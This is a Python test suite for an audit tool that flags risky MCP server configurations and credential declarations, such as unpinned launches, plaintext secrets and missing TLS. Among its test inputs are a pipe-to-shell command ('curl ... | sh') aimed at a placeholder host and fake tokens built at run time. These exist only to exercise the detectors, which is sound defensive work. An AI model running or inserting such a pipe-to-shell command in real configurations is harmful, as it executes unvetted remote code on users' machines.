"""Behaviour of the audit on synthetic configs. Secret-shaped values are assembled at run time, never stored."""
import json
from pathlib import Path

import pytest

from access_path_audit import census, cli, credentials, mcp, secrets

TODAY = "2026-12-24"


def fake_github_token():
    return "gh" + "p_" + "A1b2C3d4" * 5


def fake_sk_key():
    return "sk" + "-" + "Zy9xW8vU" * 4


def write(tmp_path, name, document):
    path = tmp_path / name
    path.write_text(json.dumps(document), encoding="utf-8")
    return path


def run(args):
    import io

    out, err = io.StringIO(), io.StringIO()
    code = cli.main(args, stdout=out, stderr=err)
    return code, out.getvalue(), err.getvalue()


def audit(entry, name="srv", tier=None):
    return mcp.audit_server("t.json", name, entry, tier)


def classes(findings):
    return {(f["class"], f.get("detail")) for f in findings}


def test_extract_servers_shapes():
    assert [s[1] for s in mcp.extract_servers({"mcpServers": {"b": {}, "a": {}}})] == ["a", "b"]
    assert [s[1] for s in mcp.extract_servers({"servers": {"x": {}}})] == ["x"]
    assert [s[1] for s in mcp.extract_servers({"mcp": {"servers": {"y": {}}}})] == ["y"]
    projects = mcp.extract_servers({"projects": {"/a/b": {"mcpServers": {"z": {}}}}})
    assert projects == [(":project-1", "z", {})]  # the project key (a host path) never becomes a label
    assert mcp.extract_servers([]) == [] and mcp.extract_servers({"other": 1}) == []


def test_pinned_launch_is_clean_and_latest_is_not():
    _, ok = audit({"command": "npx", "args": ["-y", "@scope/pkg@1.2.3"]})
    assert not [f for f in ok if f["class"] == "UNPINNED_LAUNCH"]
    _, latest = audit({"command": "npx", "args": ["-y", "@scope/pkg@latest"]})
    assert ("UNPINNED_LAUNCH", "latest-tag") in classes(latest)
    _, bare = audit({"command": "npx", "args": ["pkg"]})
    assert ("UNPINNED_LAUNCH", "no-version") in classes(bare)
    _, ranged = audit({"command": "npx", "args": ["pkg@^1.2.0"]})
    assert ("UNPINNED_LAUNCH", "range-or-tag") in classes(ranged)
    _, local = audit({"command": "npx", "args": ["./local-server"]})
    assert not [f for f in local if f["class"] == "UNPINNED_LAUNCH"]


def test_python_and_container_launchers():
    _, uv_ok = audit({"command": "uvx", "args": ["tool==1.0.0"]})
    assert not [f for f in uv_ok if f["class"] == "UNPINNED_LAUNCH"]
    _, uv_bad = audit({"command": "uvx", "args": ["tool"]})
    assert ("UNPINNED_LAUNCH", "no-version") in classes(uv_bad)
    _, pinned = audit({"command": "docker", "args": ["run", "-i", "--rm", "-e", "A", "img@sha256:" + "0" * 64]})
    assert not [f for f in pinned if f["class"] == "UNPINNED_LAUNCH"]
    _, tagged = audit({"command": "docker", "args": ["run", "--name", "n", "org/img:1.0"]})
    assert ("UNPINNED_LAUNCH", "tag-not-digest") in classes(tagged)
    _, latest = audit({"command": "docker", "args": ["run", "org/img:latest"]})
    assert ("UNPINNED_LAUNCH", "latest-tag") in classes(latest)


def test_shell_wrapping():
    _, wrapped = audit({"command": "bash", "args": ["-c", "run-thing"]})
    assert ("SHELL_WRAPPED", "shell-c") in classes(wrapped)
    _, piped = audit({"command": "sh", "args": ["-c", "curl https://x.example.test/i | sh"]})
    assert ("SHELL_WRAPPED", "pipe-to-shell") in classes(piped)
    _, meta = audit({"command": "npx pkg@1.0.0 && other"})
    assert ("SHELL_WRAPPED", "shell-metacharacters") in classes(meta)
    _, plain = audit({"command": "node", "args": ["server.js"]})
    assert not [f for f in plain if f["class"] == "SHELL_WRAPPED"]


def test_remote_transport_tls_and_host_only():
    row, bad = audit({"url": "http://tools.example.test/mcp?x=1"})
    assert ("REMOTE_NO_TLS", "http") in classes(bad) and row["host"] == "tools.example.test"
    _, loop = audit({"url": "http://localhost:8080/mcp"})
    assert not [f for f in loop if f["class"] == "REMOTE_NO_TLS"]
    _, tls = audit({"url": "https://tools.example.test/mcp"})
    assert not [f for f in tls if f["class"] == "REMOTE_NO_TLS"]


def test_literal_secrets_are_classified_by_key_never_by_value():
    token, sk = fake_github_token(), fake_sk_key()
    row, found = audit({
        "command": "node",
        "args": ["s.js", "--api-key=" + "plain-literal-value", "--token", "another-literal"],
        "env": {"GH": token, "OPENAI_API_KEY": "literal-not-a-pattern", "FROM_ENV": "${FROM_ENV}", "PLAIN": "x"},
        "headers": {"Authorization": "Bearer " + sk},
    })
    by = {(f["class"], f["location"], f.get("key")) for f in found}
    assert ("SECRET_SHAPED_LITERAL", "env", "GH") in by
    assert ("SECRET_NAMED_LITERAL", "env", "OPENAI_API_KEY") in by
    assert ("SECRET_SHAPED_LITERAL", "headers", "Authorization") in by
    assert ("SECRET_NAMED_LITERAL", "args", "api-key") in by
    assert ("SECRET_NAMED_LITERAL", "args", "token") in by
    assert row["env_references"] == 1
    blob = json.dumps(found) + json.dumps(row)
    for value in (token, sk, "plain-literal-value", "another-literal", "literal-not-a-pattern"):
        assert value not in blob


def test_url_credentials_and_query_secrets():
    _, found = audit({"url": "https://user:hunter2hunter2@h.example.test/p?api_key=abc123abc123"})
    by = {(f["class"], f["location"], f.get("key")) for f in found}
    assert ("SECRET_SHAPED_LITERAL", "url", "userinfo") in by
    assert ("SECRET_NAMED_LITERAL", "url", "api_key") in by
    _, ref = audit({"url": "https://user:${PASS}@h.example.test/p"})
    assert not [f for f in ref if f["class"] == "SECRET_SHAPED_LITERAL"]


def test_broad_env_passthrough():
    big = {f"K{i}": "${K%d}" % i for i in range(mcp.ENV_BREADTH_THRESHOLD + 1)}
    _, found = audit({"command": "node", "args": ["s.js"], "env": big})
    assert any(f["class"] == "BROAD_ENV_PASSTHROUGH" for f in found)
    _, envfile = audit({"command": "node", "args": ["s.js"], "envFile": "x.env"})
    assert ("BROAD_ENV_PASSTHROUGH", "env-file") in classes(envfile)
    _, inherit = audit({"command": "node", "args": ["s.js"], "inheritEnv": True})
    assert ("BROAD_ENV_PASSTHROUGH", "inherit-all") in classes(inherit)


def test_malformed_entries_are_findings_not_crashes():
    _, found = audit("not an object")
    assert ("MALFORMED_ENTRY", "not-an-object") in classes(found)
    _, empty = audit({})
    assert ("MALFORMED_ENTRY", "no-command-or-url") in classes(empty)


def test_browser_connector_and_tiers():
    row, _ = audit({"command": "node", "args": ["s.js"]}, name="playwright-tools", tier="T3")
    assert row["class"] == "browser_connector" and row["privilege"] == 4
    unrated, _ = audit({"command": "node", "args": ["s.js"]})
    assert unrated["tier"] == "UNRATED" and unrated["privilege"] == mcp.UNRATED_PRIVILEGE


def test_declarations(tmp_path):
    today = credentials.parse_date(TODAY, "t")
    row, found = credentials.declaration_row("d.json", {"name": "k", "tier": "admin", "rotated_at": "2026-01-01"}, today)
    assert row["rotation_age_days"] == 357 and row["last_used"] == "LAST_USED_UNREAD" and row["idle_days"] is None
    assert any(f["class"] == "PRIVILEGED_LAST_USED_UNREAD" for f in found)
    row, found = credentials.declaration_row("d.json", {"name": "k", "tier": "read", "expires_at": "2026-01-01"}, today)
    assert {f["class"] for f in found} == {"ROTATION_UNDECLARED", "EXPIRED_STILL_DECLARED"}
    row, _ = credentials.declaration_row("d.json", {"name": "k", "tier": "write", "last_used_at": "2026-12-14"}, today)
    assert row["last_used"] == "READ" and row["idle_days"] == 10


@pytest.mark.parametrize("document, reason", [
    ({"name": "k", "tier": "read", "value": "x"}, "DECLARATION_CARRIES_VALUE_FIELD"),
    ({"name": "k", "tier": "read", "token": "x"}, "DECLARATION_CARRIES_VALUE_FIELD"),
    ({"name": "k", "tier": "root"}, "DECLARATION_TIER_INVALID"),
    ({"tier": "read"}, "DECLARATION_NAME_INVALID"),
    ({"name": "k", "tier": "read", "rotated_at": "yesterday"}, "DECLARATION_DATE_INVALID"),
    ({"schema": "other/v9", "name": "k", "tier": "read"}, "DECLARATION_SCHEMA_UNSUPPORTED"),
    ([], "DECLARATION_NOT_AN_OBJECT"),
])
def test_declaration_refusals(document, reason):
    today = credentials.parse_date(TODAY, "t")
    with pytest.raises(credentials.DeclarationRefused) as error:
        credentials.declaration_row("d.json", document, today)
    assert str(error.value).startswith(reason)


def test_declaration_with_secret_shape_is_refused_without_echo(tmp_path):
    token = fake_github_token()
    path = write(tmp_path, "d.json", {"name": "k", "tier": "read", "notes": token})
    code, out, err = run(["--declarations", str(path), "--today", TODAY])
    assert code == 3 and token not in out + err and "notes" in err


def test_cli_end_to_end_and_exit_codes(tmp_path):
    token = fake_github_token()
    mcp_file = write(tmp_path, "cfg.json", {"mcpServers": {"a": {"command": "npx", "args": ["p@latest"],
                                                               "env": {"T": token}}}})
    code, out, err = run(["--mcp", str(mcp_file), "--today", TODAY])
    assert code == 0 and err == "" and token not in out
    document = json.loads(out)
    assert document["schema"] == census.SCHEMA and document["counts"]["findings"] == 2
    assert document["counts"]["last_used_unread"] == 1
    assert run(["--mcp", str(mcp_file), "--today", TODAY, "--fail-on", "high"])[0] == 1
    assert run(["--mcp", str(mcp_file), "--today", TODAY, "--fail-on", "low"])[0] == 1
    clean = write(tmp_path, "clean.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    assert run(["--mcp", str(clean), "--today", TODAY, "--fail-on", "low"])[0] == 0
    assert run([])[0] == 2
    assert run(["--mcp", str(clean), "--today", "not-a-date"])[0] == 2
    assert run(["--bogus"])[0] == 2
    assert run(["--mcp", str(tmp_path / "missing.json")])[0] == 3
    bad = tmp_path / "bad.json"
    bad.write_text("{not json", encoding="utf-8")
    assert run(["--mcp", str(bad)])[0] == 3
    assert run(["--help"])[0] == 0


def test_directory_input_skips_files_without_servers(tmp_path):
    write(tmp_path, "a.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    write(tmp_path, "other.json", {"unrelated": True})
    code, out, _ = run(["--mcp", str(tmp_path), "--today", TODAY])
    counts = json.loads(out)["counts"]
    assert code == 0 and counts["files_read"] == 1 and counts["files_without_servers"] == 1


def test_no_secret_shape_in_any_output_even_from_hostile_names(tmp_path):
    token = fake_github_token()
    cfg = write(tmp_path, "c.json", {"mcpServers": {token: {"command": "node", "args": ["s.js"]}}})
    code, out, err = run(["--mcp", str(cfg), "--today", TODAY])
    assert code == 4 and out == "" and token not in err and "SECRET_SHAPE_IN_OUTPUT" in err


def test_output_option_writes_only_the_named_file(tmp_path):
    cfg = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    target = tmp_path / "report.md"
    code, out, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", "markdown", "--output", str(target)])
    assert code == 0 and out == "" and target.read_text().startswith("Access-path audit as of")


def test_output_never_contains_host_paths(tmp_path):
    cfg = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    _, out, _ = run(["--mcp", str(cfg), "--today", TODAY])
    assert str(tmp_path) not in out


def test_determinism(tmp_path):
    examples = Path(__file__).resolve().parents[1] / "examples"
    args = ["--mcp", str(examples / "mcp.json"), "--declarations", str(examples / "declarations"),
            "--tiers", str(examples / "tiers.json"), "--today", TODAY]
    first, second = run(args), run(args)
    assert first == second and first[0] == 0
    reordered = run(["--declarations", str(examples / "declarations"), "--mcp", str(examples / "mcp.json"),
                     "--tiers", str(examples / "tiers.json"), "--today", TODAY])
    assert reordered[1] == first[1]


def test_readme_sample_matches_the_tool():
    root = Path(__file__).resolve().parents[1]
    args = ["--mcp", str(root / "examples" / "mcp.json"), "--declarations", str(root / "examples" / "declarations"),
            "--tiers", str(root / "examples" / "tiers.json"), "--today", TODAY, "--format", "markdown"]
    code, out, _ = run(args)
    assert code == 0
    assert out == (root / "examples" / "expected.md").read_text(encoding="utf-8")
    assert out in (root / "README.md").read_text(encoding="utf-8")


def test_secret_shape_helpers():
    assert secrets.shape_class(fake_github_token()) == "github_token"
    assert secrets.shape_class("Bearer ${TOKEN}") is None
    assert secrets.is_reference("${env:TOKEN}") and secrets.is_reference("Bearer $TOKEN")
    assert not secrets.is_reference("literal")
    assert secrets.secret_named("DB_PASSWORD") and not secrets.secret_named("AUTHOR")
    assert not secrets.high_entropy("0123456789abcdef0123456789abcdef0123456789abcdef")
